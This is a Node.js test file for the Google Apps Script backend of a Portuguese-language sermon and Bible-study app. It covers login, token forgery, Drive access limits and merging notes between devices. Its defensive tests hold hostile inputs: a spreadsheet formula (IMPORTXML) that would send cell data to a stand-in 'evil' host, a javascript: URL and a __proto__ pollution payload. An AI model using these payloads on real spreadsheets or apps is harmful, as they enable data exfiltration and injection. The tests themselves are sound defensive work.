// Testa o Code.gs (backend) com um "Apps Script" simulado em memória. Rode: node tests/codegs.test.js
const vm = require("vm");
const fs = require("fs");
const crypto = require("crypto");
const assert = require("assert");

const path = require("path");
const CODE = fs.readFileSync(path.join(__dirname, "..", "google-apps-script", "Code.gs"), "utf8");

function makeEnv() {
  const props = {};
  const cache = {};
  const sheets = {};
  const textFormatted = new Set();   // "Sheet!r,c" gravados com formato texto
  const driveTree = {};              // id -> {parents:[ids]}
  const logs = [];

  class Range {
    constructor(sh, r, c, nr, nc) { this.sh = sh; this.r = r; this.c = c; this.nr = nr; this.nc = nc; }
    setValues(v) { for (let i = 0; i < v.length; i++) for (let j = 0; j < v[i].length; j++) {
      const row = this.r - 1 + i; const col = this.c - 1 + j;
      if (row >= this.sh.max) throw new Error("As coordenadas ou dimensões do intervalo estão fora das dimensões da planilha.");
      while (this.sh.rows.length <= row) this.sh.rows.push([]);
      while (this.sh.rows[row].length < col) this.sh.rows[row].push("");
      this.sh.rows[row][col] = v[i][j];
    } return this; }
    setValue(v) { return this.setValues([[v]]); }
    setNumberFormat(f) { if (f === "@") for (let i = 0; i < this.nr; i++) for (let j = 0; j < this.nc; j++) textFormatted.add(`${this.sh.name}!${this.r + i},${this.c + j}`); return this; }
    setFontWeight() { return this; }
    getValues() { const out = []; for (let i = 0; i < this.nr; i++) { const row = []; for (let j = 0; j < this.nc; j++) row.push((this.sh.rows[this.r - 1 + i] || [])[this.c - 1 + j] ?? ""); out.push(row); } return out; }
  }
  class Sheet {
    constructor(name) { this.name = name; this.rows = []; this.max = 1000; }      // o Google Sheets cria abas com 1000 linhas
    getMaxRows() { return this.max; }
    insertRowsAfter(after, n) { this.max += n; }
    getRange(r, c, nr = 1, nc = 1) { return new Range(this, r, c, nr, nc); }
    getDataRange() { const w = Math.max(0, ...this.rows.map(r => r.length)); const self = this; return { getValues: () => self.rows.map(r => { const x = r.slice(); while (x.length < w) x.push(""); return x; }) }; }
    getLastRow() { return this.rows.length; }
    deleteRow(n) { this.rows.splice(n - 1, 1); }
  }
  const ss = {
    getSheetByName: n => sheets[n] || null,
    insertSheet: n => (sheets[n] = new Sheet(n)),
    getName: () => "mock"
  };
  const sha = (alg, data, key) => {
    const buf = key !== undefined ? crypto.createHmac("sha256", key).update(data).digest() : crypto.createHash("sha256").update(data).digest();
    return Array.from(new Int8Array(buf));
  };
  const ctx = {
    console, Date, JSON, Math, String, Number, Array, Object, RegExp, Error, parseInt,
    Logger: { log: m => logs.push(String(m)) },
    SpreadsheetApp: { openById: () => ss },
    PropertiesService: { getScriptProperties: () => ({ getProperty: k => (k in props ? props[k] : null), setProperty: (k, v) => { props[k] = v; } }) },
    CacheService: { getScriptCache: () => ({
      get: k => (k in cache ? cache[k] : null),
      put: (k, v) => { cache[k] = v; },
      remove: k => { delete cache[k]; } }) },
    LockService: { getScriptLock: () => ({ waitLock() {}, releaseLock() {} }) },
    Utilities: {
      DigestAlgorithm: { SHA_256: 1 }, Charset: { UTF_8: "UTF-8" },
      getUuid: () => crypto.randomUUID(),
      computeHmacSha256Signature: (v, k) => sha(0, v, k),
      computeDigest: (alg, v) => sha(alg, v),
      base64EncodeWebSafe: (s) => Buffer.from(s, "utf8").toString("base64").replace(/\+/g, "-").replace(/\//g, "_"),
      base64DecodeWebSafe: (s) => Array.from(new Int8Array(Buffer.from(s.replace(/-/g, "+").replace(/_/g, "/"), "base64"))),
      newBlob: bytes => ({ getDataAsString: () => Buffer.from(Uint8Array.from(bytes.map(b => (b < 0 ? b + 256 : b)))).toString("utf8") })
    },
    ContentService: { MimeType: { JSON: "json" }, createTextOutput: s => ({ text: s, setMimeType() { return this; } }) },
    MimeType: { GOOGLE_DOCS: "gdoc" },
    DriveApp: {
      Access: { PRIVATE: "PRIVATE", ANYONE: "ANYONE", ANYONE_WITH_LINK: "ANYONE_WITH_LINK" },
      getRootFolder: () => ({ getName: () => "root" }),
      getFolderById: id => mkItem(id),
      getFileById: id => mkItem(id),
      createFolder: name => { const id = "FOLDER_" + crypto.randomUUID().slice(0, 12); driveTree[id] = { parents: [], name, owner: "admin@x.com", access: "PRIVATE" }; return mkItem(id); }
    },
    DocumentApp: { create: t => { createdDocs.push(t); const id = "DOC_" + crypto.randomUUID().slice(0, 12); driveTree[id] = { parents: [], name: t, owner: "admin@x.com", access: "PRIVATE" }; return { getBody: () => ({ setText() {} }), saveAndClose() {}, getUrl: () => "https://docs.google.com/document/d/" + id, getId: () => id }; } },
    UrlFetchApp: { fetch: () => ({ getResponseCode: () => 200, getContentText: () => "[]" }) }
  };
  const createdDocs = [];
  function mkItem(id) {
    if (!driveTree[id]) throw new Error("not found " + id);
    const meta = driveTree[id];
    const userObj = (em) => ({ getEmail: () => em });
    return {
      getId: () => id, getName: () => meta.name || id, getUrl: () => "https://drive.google.com/x/" + id, getMimeType: () => meta.mime || "text/plain",
      isTrashed: () => !!meta.trashed,
      getSharingAccess: () => meta.access || "PRIVATE",
      getOwner: () => meta.owner ? userObj(meta.owner) : null,
      getEditors: () => (meta.editors || []).map(userObj),
      getViewers: () => (meta.viewers || []).map(userObj),
      moveTo: (folder) => { meta.parents = [folder.getId()]; },
      getFiles: () => { const kids = Object.keys(driveTree).filter(k => driveTree[k].parents.includes(id)); let i = 0; return { hasNext: () => i < kids.length, next: () => { const k = kids[i++]; const m = mkItem(k); m.getLastUpdated = () => new Date(); return m; } }; },
      getParents: () => { const ps = meta.parents; let i = 0; return { hasNext: () => i < ps.length, next: () => mkItem(ps[i++]) }; },
      getBlob: () => ({ getDataAsString: () => meta.text !== undefined ? meta.text : "texto do arquivo" })
    };
  }
  vm.createContext(ctx);
  vm.runInContext(CODE, ctx);
  const call = (body) => JSON.parse(ctx.doPost({ postData: { contents: JSON.stringify(body) } }).text);
  return { ctx, props, cache, sheets, textFormatted, driveTree, createdDocs, logs, call, ss };
}

const hex = (s) => crypto.createHash("sha256").update(s).digest("hex");
const pwKeyFor = (email, pass) => crypto.pbkdf2Sync(pass, "verbo-exegese:v2:" + email, 1000, 32, "sha256").toString("hex"); // 1000 iter só no teste
let passed = 0;
function t(name, fn) { try { fn(); console.log("  ok  " + name); passed++; } catch (e) { console.log("FALHOU " + name + "\n      " + e.message); process.exitCode = 1; } }

const E = makeEnv();
E.ctx.configurarSeguranca();

console.log("\n== Cadastro ==");
t("cadastro fechado por padrão", () => {
  const r = E.call({ action: "register", email: "novo@x.com", name: "Novo", pwKey: pwKeyFor("novo@x.com", "senha1234") });
  assert.strictEqual(r.ok, false); assert.match(r.error, /fechado/i);
});
t("e-mail liberado em ALLOWED_EMAILS consegue cadastrar", () => {
  E.props.ALLOWED_EMAILS = "ana@x.com, bia@x.com";
  const r = E.call({ action: "register", email: "ana@x.com", name: "Ana", pwKey: pwKeyFor("ana@x.com", "senha1234") });
  assert.strictEqual(r.ok, true); assert.ok(r.token);
});
t("hash guardado não é a chave enviada (tem salt + pepper)", () => {
  const row = E.sheets.Users.rows.find(r => r[0] === "ana@x.com");
  assert.notStrictEqual(row[2], pwKeyFor("ana@x.com", "senha1234")); assert.ok(row[5]); assert.strictEqual(row[6], "v2");
});
t("e-mail duplicado é recusado", () => {
  const r = E.call({ action: "register", email: "ana@x.com", name: "Ana2", pwKey: pwKeyFor("ana@x.com", "outra1234") });
  assert.strictEqual(r.ok, false);
});
t("pwKey inválida é recusada", () => {
  const r = E.call({ action: "register", email: "bia@x.com", name: "Bia", pwKey: "123" });
  assert.strictEqual(r.ok, false);
});

console.log("\n== Login ==");
t("login correto devolve token", () => {
  const r = E.call({ action: "login", email: "ana@x.com", pwKey: pwKeyFor("ana@x.com", "senha1234"), legacyHash: "" });
  assert.strictEqual(r.ok, true); assert.ok(r.token); assert.strictEqual(r.user.email, "ana@x.com");
});
t("senha errada falha com mensagem genérica", () => {
  const r = E.call({ action: "login", email: "ana@x.com", pwKey: pwKeyFor("ana@x.com", "errada"), legacyHash: "" });
  assert.strictEqual(r.ok, false); assert.match(r.error, /inválidos/);
});
t("e-mail inexistente dá a MESMA mensagem", () => {
  const r = E.call({ action: "login", email: "fantasma@x.com", pwKey: pwKeyFor("f", "x"), legacyHash: "" });
  assert.strictEqual(r.ok, false); assert.match(r.error, /inválidos/);
});
t("bloqueia após 5 erros, mesmo com a senha certa", () => {
  for (let i = 0; i < 5; i++) E.call({ action: "login", email: "ana@x.com", pwKey: pwKeyFor("ana@x.com", "chute" + i), legacyHash: "" });
  const r = E.call({ action: "login", email: "ana@x.com", pwKey: pwKeyFor("ana@x.com", "senha1234"), legacyHash: "" });
  assert.strictEqual(r.ok, false); assert.match(r.error, /tentativas/i);
  Object.keys(E.cache).forEach(k => delete E.cache[k]);   // simula passar os 15 min
});
t("conta antiga (SHA-256 simples) entra e é migrada para v2", () => {
  const email = "velho@x.com", pass = "senhaantiga";
  E.sheets.Users.rows.push([email, "Velho", hex(email + ":" + pass), "", "2025-01-01T00:00:00Z"]);
  const bad = E.call({ action: "login", email, pwKey: pwKeyFor(email, pass), legacyHash: hex(email + ":errada") });
  assert.strictEqual(bad.ok, false);
  const r = E.call({ action: "login", email, pwKey: pwKeyFor(email, pass), legacyHash: hex(email + ":" + pass) });
  assert.strictEqual(r.ok, true);
  const row = E.sheets.Users.rows.find(x => x[0] === email);
  assert.strictEqual(row[6], "v2"); assert.notStrictEqual(row[2], hex(email + ":" + pass));
  const again = E.call({ action: "login", email, pwKey: pwKeyFor(email, pass), legacyHash: "" });   // agora sem legado
  assert.strictEqual(again.ok, true);
});
t("hash legado roubado NÃO serve mais depois da migração", () => {
  const email = "velho@x.com";
  const r = E.call({ action: "login", email, pwKey: pwKeyFor(email, "outra"), legacyHash: hex(email + ":senhaantiga") });
  assert.strictEqual(r.ok, false);
});

console.log("\n== Token ==");
const tokA = E.call({ action: "login", email: "ana@x.com", pwKey: pwKeyFor("ana@x.com", "senha1234"), legacyHash: "" }).token;
E.props.ALLOWED_EMAILS += ",bia@x.com";
const tokB = E.call({ action: "register", email: "bia@x.com", name: "Bia", pwKey: pwKeyFor("bia@x.com", "senhaBia123") }).token;
t("ação sem token é recusada (code AUTH)", () => {
  const r = E.call({ action: "save_user_data", studyNotes: {} });
  assert.strictEqual(r.ok, false); assert.strictEqual(r.code, "AUTH");
});
t("token adulterado é recusado", () => {
  const [p, s] = tokA.split(".");
  const forged = Buffer.from(JSON.stringify({ e: "bia@x.com", x: Date.now() + 1e9, v: "1" })).toString("base64");
  assert.strictEqual(E.call({ action: "save_user_data", token: forged + "." + s }).code, "AUTH");
  assert.strictEqual(E.call({ action: "save_user_data", token: p + "." + (s[0] === "0" ? "1" : "0") + s.slice(1) }).code, "AUTH");   // sempre muda o 1º caractere (antes, 1 em 256 vezes a assinatura "adulterada" era a original)
});
t("e-mail enviado no corpo é IGNORADO (dados vão para o dono do token)", () => {
  const r = E.call({ action: "save_user_data", token: tokA, email: "bia@x.com", studyNotes: { a: 1 } });
  assert.strictEqual(r.ok, true);
  const rows = E.sheets.UserData.rows.filter(x => x[0]);
  assert.ok(rows.find(x => x[0] === "ana@x.com")); assert.ok(!rows.find(x => x[0] === "bia@x.com"));
});
t("revogarTodasAsSessoes derruba tokens antigos", () => {
  E.ctx.revogarTodasAsSessoes();
  assert.strictEqual(E.call({ action: "save_user_data", token: tokA, studyNotes: {} }).code, "AUTH");
});
const tokA2 = E.call({ action: "login", email: "ana@x.com", pwKey: pwKeyFor("ana@x.com", "senha1234"), legacyHash: "" }).token;
const tokB2 = E.call({ action: "login", email: "bia@x.com", pwKey: pwKeyFor("bia@x.com", "senhaBia123"), legacyHash: "" }).token;
t("token vencido é recusado", () => {
  const realNow = E.ctx.Date.now;
  const exp = JSON.parse(Buffer.from(tokA2.split(".")[0], "base64").toString()).x;
  const OrigDate = E.ctx.Date;
  E.ctx.Date = class extends OrigDate { static now() { return exp + 1000; } };
  try { assert.strictEqual(E.call({ action: "save_user_data", token: tokA2, studyNotes: {} }).code, "AUTH"); }
  finally { E.ctx.Date = OrigDate; }
});

console.log("\n== Pregações ==");
t("Ana salva pregação pública; autor = nome da conta (não o enviado)", () => {
  const r = E.call({ action: "save_sermon", token: tokA2, sermon: { id: "usr-1", title: "Romanos 8", ref: "Rm 8", visibility: "public", authorName: "Papa Francisco", content: "texto", driveUrl: "javascript:alert(1)" } });
  assert.strictEqual(r.ok, true);
  const row = E.sheets.Sermons.rows.find(x => x[0] === "usr-1");
  assert.strictEqual(row[2], "Ana"); assert.strictEqual(row[8], "");   // driveUrl perigosa descartada
});
t("Bia NÃO consegue sobrescrever pregação da Ana (mesmo id)", () => {
  const r = E.call({ action: "save_sermon", token: tokB2, sermon: { id: "usr-1", title: "Sequestrada", visibility: "public" } });
  assert.strictEqual(r.ok, false); assert.match(r.error, /outro usuário/);
  assert.strictEqual(E.sheets.Sermons.rows.find(x => x[0] === "usr-1")[3], "Romanos 8");
});
t("lista pública não expõe e-mail de ninguém", () => {
  const out = JSON.parse(E.ctx.doGet({ parameter: { action: "public_sermons" } }).text);
  assert.strictEqual(out.sermons.length, 1); assert.strictEqual(out.sermons[0].userEmail, ""); assert.strictEqual(out.sermons[0].authorName, "Ana");
});
t("pregação privada da Ana não aparece para a Bia", () => {
  E.call({ action: "save_sermon", token: tokA2, sermon: { id: "usr-2", title: "Segredo", visibility: "private" } });
  const r = E.call({ action: "login", email: "bia@x.com", pwKey: pwKeyFor("bia@x.com", "senhaBia123"), legacyHash: "" });
  assert.ok(!r.sermons.find(s => s.id === "usr-2")); assert.ok(r.sermons.find(s => s.id === "usr-1"));
  const ana = E.call({ action: "login", email: "ana@x.com", pwKey: pwKeyFor("ana@x.com", "senha1234"), legacyHash: "" });
  assert.ok(ana.sermons.find(s => s.id === "usr-2")); assert.strictEqual(ana.sermons.find(s => s.id === "usr-2").userEmail, "ana@x.com");
});
t("id inválido é recusado", () => {
  assert.strictEqual(E.call({ action: "save_sermon", token: tokA2, sermon: { id: "a'b\"c", title: "x" } }).ok, false);
});
t("injeção de fórmula: célula é gravada com formato TEXTO", () => {
  E.call({ action: "save_sermon", token: tokA2, sermon: { id: "usr-3", title: '=IMPORTXML("http://evil/"&A1,"//a")', visibility: "private", content: "=1+1" } });
  const idx = E.sheets.Sermons.rows.findIndex(x => x[0] === "usr-3");
  const row = E.sheets.Sermons.rows[idx];
  assert.ok(String(row[3]).startsWith("="));
  for (const col of [1, 4, 11]) assert.ok(E.textFormatted.has(`Sermons!${idx + 1},${col}`), "coluna " + col + " sem formato texto");
});

console.log("\n== Drive ==");
E.driveTree.ROOTFOLDER00000000 = { parents: [] };
E.driveTree["12ceUNqZhH1GHDBuxF7bkbDPRZHafmLTY"] = { parents: [] };
E.driveTree.SUBPASTA0000000000 = { parents: ["12ceUNqZhH1GHDBuxF7bkbDPRZHafmLTY"] };
E.driveTree.DOCDENTRO000000000 = { parents: ["SUBPASTA0000000000"] };
E.driveTree.DOCSECRETO00000000 = { parents: ["ROOTFOLDER00000000"] };
t("lista pasta padrão (liberada)", () => {
  const r = E.call({ action: "list_drive_folder", token: tokA2, folderId: "12ceUNqZhH1GHDBuxF7bkbDPRZHafmLTY" });
  assert.strictEqual(r.ok, true);
});
t("lê arquivo dentro de subpasta da pasta padrão", () => {
  const r = E.call({ action: "read_drive_doc", token: tokA2, fileId: "DOCDENTRO000000000" });
  assert.strictEqual(r.ok, true); assert.match(r.text, /texto/);
});
t("NÃO lê arquivo fora das pastas liberadas", () => {
  const r = E.call({ action: "read_drive_doc", token: tokA2, fileId: "DOCSECRETO00000000" });
  assert.strictEqual(r.ok, false); assert.match(r.error, /liberado/);
});
t("NÃO lista pasta fora das liberadas", () => {
  assert.strictEqual(E.call({ action: "list_drive_folder", token: tokA2, folderId: "ROOTFOLDER00000000" }).ok, false);
});
t("sem login, Drive é recusado", () => {
  assert.strictEqual(E.call({ action: "read_drive_doc", fileId: "DOCDENTRO000000000" }).code, "AUTH");
});
t("usuário NÃO consegue salvar pasta privada do admin nem pasta de backups (BE-01)", () => {
  E.props.BACKUP_FOLDER_ID = "BACKUPFOLDER000000";
  E.driveTree.BACKUPFOLDER000000 = { parents: [], owner: "admin@x.com", access: "ANYONE_WITH_LINK" };
  E.driveTree.BACKUPFILE00000000 = { parents: ["BACKUPFOLDER000000"], owner: "admin@x.com" };
  assert.strictEqual(E.call({ action: "save_drive_folder", token: tokB2, driveFolderUrl: "https://drive.google.com/drive/folders/ROOTFOLDER00000000?usp=sharing" }).ok, false);
  assert.strictEqual(E.call({ action: "save_drive_folder", token: tokB2, driveFolderUrl: "https://drive.google.com/drive/folders/BACKUPFOLDER000000" }).ok, false);
  assert.strictEqual(E.call({ action: "read_drive_doc", token: tokB2, fileId: "DOCSECRETO00000000" }).ok, false);
  assert.strictEqual(E.call({ action: "list_drive_folder", token: tokB2, folderId: "BACKUPFOLDER000000" }).ok, false);
  assert.strictEqual(E.call({ action: "read_drive_doc", token: tokB2, fileId: "BACKUPFILE00000000" }).ok, false);
});
t("pasta compartilhada com o usuário (ou com link público) pode ser salva e lida", () => {
  E.driveTree.PASTA_BIA00000000 = { parents: [], viewers: ["bia@x.com"], access: "PRIVATE" };
  E.driveTree.DOC_BIA0000000000 = { parents: ["PASTA_BIA00000000"], text: "ok bia" };
  const r = E.call({ action: "save_drive_folder", token: tokB2, driveFolderUrl: "https://drive.google.com/drive/folders/PASTA_BIA00000000?usp=sharing" });
  assert.strictEqual(r.ok, true);
  assert.strictEqual(E.call({ action: "read_drive_doc", token: tokB2, fileId: "DOC_BIA0000000000" }).ok, true);
  assert.strictEqual(E.call({ action: "read_drive_doc", token: tokA2, fileId: "DOC_BIA0000000000" }).ok, false);
});
t("read_drive_doc recusa arquivo na lixeira e avisa truncated acima de 28 mil chars (BE-11)", () => {
  E.driveTree.DOC_LIXO000000000 = { parents: ["SUBPASTA0000000000"], trashed: true };
  E.driveTree.DOC_LONGO00000000 = { parents: ["SUBPASTA0000000000"], text: "a".repeat(29000) };
  assert.strictEqual(E.call({ action: "read_drive_doc", token: tokA2, fileId: "DOC_LIXO000000000" }).ok, false);
  const bigDoc = E.call({ action: "read_drive_doc", token: tokA2, fileId: "DOC_LONGO00000000" });
  assert.strictEqual(bigDoc.ok, true); assert.strictEqual(bigDoc.truncated, true); assert.strictEqual(bigDoc.text.length, 28000);
});

console.log("\n== Outros ==");
t("save_doc exige login", () => assert.strictEqual(E.call({ action: "save_doc", title: "x", text: "y" }).code, "AUTH"));
t("save_doc logado funciona", () => assert.strictEqual(E.call({ action: "save_doc", token: tokA2, title: "x", text: "y" }).ok, true));
t("ação desconhecida", () => assert.strictEqual(E.call({ action: "apagar_tudo", token: tokA2 }).ok, false));
t("erro interno não vaza detalhes", () => {
  E.driveTree.QUEBRADO0000000000 = { parents: [] };
  const r = E.call({ action: "read_drive_doc", token: tokA2, fileId: "INEXISTENTE0000000" });
  assert.strictEqual(r.ok, false); assert.doesNotMatch(r.error, /not found|Error:/);
});
t("JSONP removido: GET com data/callback não executa ações", () => {
  const out = E.ctx.doGet({ parameter: { callback: "x", data: JSON.stringify({ action: "login" }) } }).text;
  assert.ok(!out.startsWith("x(")); assert.strictEqual(JSON.parse(out).ok, true);   // só ping
});
t("Ligonier tem limite de uso", () => {
  let blocked = false;
  for (let i = 0; i < 70; i++) { const r = E.call({ action: "fetch_ligonier", query: "romanos" }); if (!r.ok && /Limite/.test(r.error)) { blocked = true; break; } }
  assert.ok(blocked);
});


console.log("\n== Dados grandes (divisão em células) ==");
const tokAna = E.call({ action: "login", email: "ana@x.com", pwKey: pwKeyFor("ana@x.com", "senha1234"), legacyHash: "" }).token;
E.props.ALLOWED_EMAILS += ",zeca@x.com,ma@x.com";
const tokZeca = E.call({ action: "register", email: "zeca@x.com", name: "Zeca", pwKey: pwKeyFor("zeca@x.com", "senhaZeca123") }).token;
const loginZeca = () => E.call({ action: "login", email: "zeca@x.com", pwKey: pwKeyFor("zeca@x.com", "senhaZeca123"), legacyHash: "" });
const big = {}; for (let i = 0; i < 400; i++) big["1:" + i] = { obs: "x".repeat(300), int: "ç".repeat(100), _ts: 1000 + i };
const bigLen = JSON.stringify(big).length;
t("notas de " + bigLen + " caracteres salvam e voltam idênticas", () => {
  assert.ok(bigLen > 100000);
  assert.strictEqual(E.call({ action: "save_user_data", token: tokZeca, studyNotes: big, verseMarks: { a: { _ts: 5 } }, illustrations: [{ id: "ilus-1", title: "t" }] }).ok, true);
  const r = loginZeca();
  assert.deepStrictEqual(r.userData.studyNotes, big); assert.deepStrictEqual(r.userData.verseMarks, { a: { _ts: 5 } }); assert.strictEqual(r.userData.illustrations.length, 1);
});
t("nenhuma célula passa de 50 mil caracteres", () => {
  Object.values(E.sheets).forEach(sh => sh.rows.forEach(r => r.forEach(c => assert.ok(String(c).length <= 50000, sh.name + " tem célula de " + String(c).length))));
});
t("a resposta do salvamento já traz os dados mesclados", () => {
  const r = E.call({ action: "save_user_data", token: tokZeca, studyNotes: { novo: { obs: "n", _ts: 9 } }, verseMarks: {}, illustrations: [] });
  assert.strictEqual(r.ok, true); assert.strictEqual(Object.keys(r.userData.studyNotes).length, 401);
});

console.log("\n== Mesclagem entre aparelhos ==");
const tokMa = E.call({ action: "register", email: "ma@x.com", name: "Ma", pwKey: pwKeyFor("ma@x.com", "senhaMa12345") }).token;
const saveMa = (d) => E.call(Object.assign({ action: "save_user_data", token: tokMa }, d));
t("dois aparelhos editando capítulos diferentes: nada se perde", () => {
  saveMa({ studyNotes: { "1:1": { obs: "do celular", _ts: 100 } } });
  const r = saveMa({ studyNotes: { "1:2": { obs: "do pc", _ts: 200 } } });     // o PC nunca viu o capítulo 1
  assert.strictEqual(r.userData.studyNotes["1:1"].obs, "do celular");
  assert.strictEqual(r.userData.studyNotes["1:2"].obs, "do pc");
});
t("mesmo capítulo: vence a edição mais recente, venha de onde vier", () => {
  saveMa({ studyNotes: { "2:1": { obs: "novo", _ts: 500 } } });
  const r = saveMa({ studyNotes: { "2:1": { obs: "velho (aparelho desatualizado)", _ts: 300 } } });
  assert.strictEqual(r.userData.studyNotes["2:1"].obs, "novo");
  const r2 = saveMa({ studyNotes: { "2:1": { obs: "ainda mais novo", _ts: 900 } } });
  assert.strictEqual(r2.userData.studyNotes["2:1"].obs, "ainda mais novo");
});
t("sem data (dados antigos): fica a versão mais completa", () => {
  saveMa({ studyNotes: { "3:1": { obs: "texto longo e completo da nota" } } });
  const r = saveMa({ studyNotes: { "3:1": { obs: "curto" } } });
  assert.strictEqual(r.userData.studyNotes["3:1"].obs, "texto longo e completo da nota");
});
t("aparelho novo enviando vazio não apaga o que está na nuvem", () => {
  const r = saveMa({ studyNotes: {}, verseMarks: {}, illustrations: [] });
  assert.ok(Object.keys(r.userData.studyNotes).length >= 4);
  assert.ok(r.userData.studyNotes["1:1"]);
});
t("marcações são mescladas por versículo", () => {
  saveMa({ verseMarks: { "1:1:1": { color: "red", _ts: 10 } } });
  const r = saveMa({ verseMarks: { "1:1:2": { color: "blue", _ts: 20 }, "1:1:1": { color: "green", _ts: 30 } } });
  assert.strictEqual(r.userData.verseMarks["1:1:1"].color, "green"); assert.strictEqual(r.userData.verseMarks["1:1:2"].color, "blue");
});
t("ilustrações: união por id, mais novas primeiro", () => {
  saveMa({ illustrations: [{ id: "ilus-1000", title: "A" }] });
  const r = saveMa({ illustrations: [{ id: "ilus-2000", title: "B" }, { id: "ilus-1000", title: "A" }] });
  assert.deepStrictEqual(r.userData.illustrations.map(i => i.id), ["ilus-2000", "ilus-1000"]);
});
t("ilustração apagada em um aparelho não volta pelo outro", () => {
  const r = saveMa({ illustrations: [{ id: "ilus-1000", title: "A" }], illusDeleted: { "ilus-2000": 5000 } });   // este aparelho ainda tem a 1000 e apagou a 2000
  assert.deepStrictEqual(r.userData.illustrations.map(i => i.id), ["ilus-1000"]);
  const r2 = saveMa({ illustrations: [{ id: "ilus-2000", title: "B" }] });                                       // aparelho desatualizado reenvia a apagada
  assert.ok(!r2.userData.illustrations.some(i => i.id === "ilus-2000"));
  assert.strictEqual(loginMa().userData.illusDeleted["ilus-2000"], 5000);
});
function loginMa() { return E.call({ action: "login", email: "ma@x.com", pwKey: pwKeyFor("ma@x.com", "senhaMa12345"), legacyHash: "" }); }
t("chaves perigosas (__proto__) são ignoradas", () => {
  const evil = JSON.parse('{"__proto__": {"polluted": true}, "ok": {"obs": "1", "_ts": 1}}');
  const r = saveMa({ studyNotes: evil });
  assert.strictEqual(({}).polluted, undefined); assert.ok(r.userData.studyNotes.ok);
});
t("dados do login = dados mesclados salvos", () => {
  const r = loginMa();
  assert.strictEqual(r.userData.studyNotes["1:1"].obs, "do celular"); assert.strictEqual(r.userData.studyNotes["2:1"].obs, "ainda mais novo");
});

console.log("\n== Dados grandes (continuação) ==");

t("conta antiga com dados na própria linha (UserData) ainda carrega", () => {
  const email = "velho@x.com";
  E.sheets.UserData.rows.push([email, JSON.stringify({ velha: "nota" }), "{}", "[]", "2025-01-01"]);
  const r = E.call({ action: "login", email, pwKey: pwKeyFor(email, "senhaantiga"), legacyHash: "" });
  assert.deepStrictEqual(r.userData.studyNotes, { velha: "nota" });
});
t("um usuário não enxerga os dados do outro", () => {
  E.call({ action: "save_user_data", token: tokAna, studyNotes: { so_da_ana: 1 }, verseMarks: {}, illustrations: [] });
  const r = E.call({ action: "login", email: "bia@x.com", pwKey: pwKeyFor("bia@x.com", "senhaBia123"), legacyHash: "" });
  assert.ok(!JSON.stringify(r.userData || {}).includes("so_da_ana"));
});
t("pregação longa (100 mil caracteres) é salva inteira e aparece na lista pública", () => {
  const content = "Linha de sermão ção.\n".repeat(5000);
  assert.ok(content.length > 90000);
  assert.strictEqual(E.call({ action: "save_sermon", token: tokAna, sermon: { id: "usr-big", title: "Longa", visibility: "public", content } }).ok, true);
  const pub = JSON.parse(E.ctx.doGet({ parameter: { action: "public_sermons" } }).text).sermons.find(s => s.id === "usr-big");
  assert.strictEqual(pub.content, content);
  const own = E.call({ action: "login", email: "ana@x.com", pwKey: pwKeyFor("ana@x.com", "senha1234"), legacyHash: "" }).sermons.find(s => s.id === "usr-big");
  assert.strictEqual(own.content, content);
});
t("encurtar a pregação remove o excedente da aba Blobs", () => {
  assert.ok(E.sheets.Blobs.rows.some(r => r[1] === "sermon:usr-big"));
  E.call({ action: "save_sermon", token: tokAna, sermon: { id: "usr-big", title: "Longa", visibility: "public", content: "curta agora" } });
  assert.ok(!E.sheets.Blobs.rows.some(r => r[1] === "sermon:usr-big"));
  const pub = JSON.parse(E.ctx.doGet({ parameter: { action: "public_sermons" } }).text).sermons.find(s => s.id === "usr-big");
  assert.strictEqual(pub.content, "curta agora");
});
t("acima do teto de segurança dá erro claro", () => {
  const r = E.call({ action: "save_user_data", token: tokAna, studyNotes: { x: "a".repeat(3100000) } });
  assert.strictEqual(r.ok, false); assert.match(r.error, /limite/);
});



console.log("\n== Versão, relógio, palavras-chave e conflito de pregação ==");
t("ping informa a versão do backend e a hora do servidor", () => {
  const r = JSON.parse(E.ctx.doGet({ parameter: { action: "ping" } }).text);
  assert.strictEqual(r.ok, true); assert.ok(r.version >= 3); assert.ok(Math.abs(r.serverTime - Date.now()) < 60000);
});
t("login e salvamento devolvem serverTime", () => {
  assert.ok(loginMa().serverTime > 0);
  assert.ok(saveMa({ studyNotes: {} }).serverTime > 0);
});
t("palavras-chave: união por palavra, a edição mais recente vence (inclusive apagar)", () => {
  saveMa({ kwMap: { graça: { _ts: 10, del: false }, fé: { _ts: 10, del: false } } });
  let r = saveMa({ kwMap: { esperança: { _ts: 20, del: false }, fé: { _ts: 30, del: true } } });
  assert.strictEqual(r.userData.kwMap["graça"].del, false);
  assert.strictEqual(r.userData.kwMap["esperança"].del, false);
  assert.strictEqual(r.userData.kwMap["fé"].del, true);
  r = saveMa({ kwMap: { fé: { _ts: 15, del: false } } });                      // aparelho desatualizado tenta "ressuscitar" a palavra
  assert.strictEqual(r.userData.kwMap["fé"].del, true);
  assert.strictEqual(loginMa().userData.kwMap["esperança"]._ts, 20);
});
const sermonMa = (o, extra) => E.call(Object.assign({ action: "save_sermon", token: tokMa, sermon: Object.assign({ id: "usr-conf", title: "Romanos 8", ref: "Romanos 8", visibility: "private", content: "versão A" }, o) }, extra || {}));
const mySermon = (id) => loginMa().sermons.find(s => s.id === id);
t("salvar pregação devolve updatedAt e a lista traz o mesmo valor", () => {
  const r = sermonMa({});
  assert.strictEqual(r.ok, true); assert.ok(r.updatedAt);
  assert.strictEqual(mySermon("usr-conf").updatedAt, r.updatedAt);
});
let baseAt;
t("salvar a partir da versão atual (base igual) não gera conflito", () => {
  baseAt = mySermon("usr-conf").updatedAt;
  const r = sermonMa({ content: "versão B" }, { baseUpdatedAt: baseAt });
  assert.strictEqual(r.ok, true); assert.ok(!r.conflict); baseAt = r.updatedAt;
  assert.strictEqual(mySermon("usr-conf").content, "versão B");
});
t("salvar a partir de versão antiga vira cópia de conflito e preserva a da planilha", () => {
  const stale = "1999-01-01T00:00:00.000Z";
  const r = sermonMa({ content: "versão C (aparelho desatualizado)" }, { baseUpdatedAt: stale });
  assert.strictEqual(r.ok, true); assert.strictEqual(r.conflict, true);
  assert.strictEqual(r.current.content, "versão B");                         // a da planilha foi mantida e devolvida
  assert.strictEqual(r.originalId, "usr-conf");
  assert.notStrictEqual(r.copy.id, "usr-conf"); assert.match(r.copy.id, /^[A-Za-z0-9_.-]{1,64}$/);
  const copia = mySermon(r.copy.id);
  assert.strictEqual(copia.content, "versão C (aparelho desatualizado)"); assert.match(copia.title, /cópia de conflito/);
  assert.strictEqual(copia.visibility, "private");
  assert.strictEqual(mySermon("usr-conf").content, "versão B");
});
t("sem baseUpdatedAt (cliente antigo) mantém o comportamento de sobrescrever", () => {
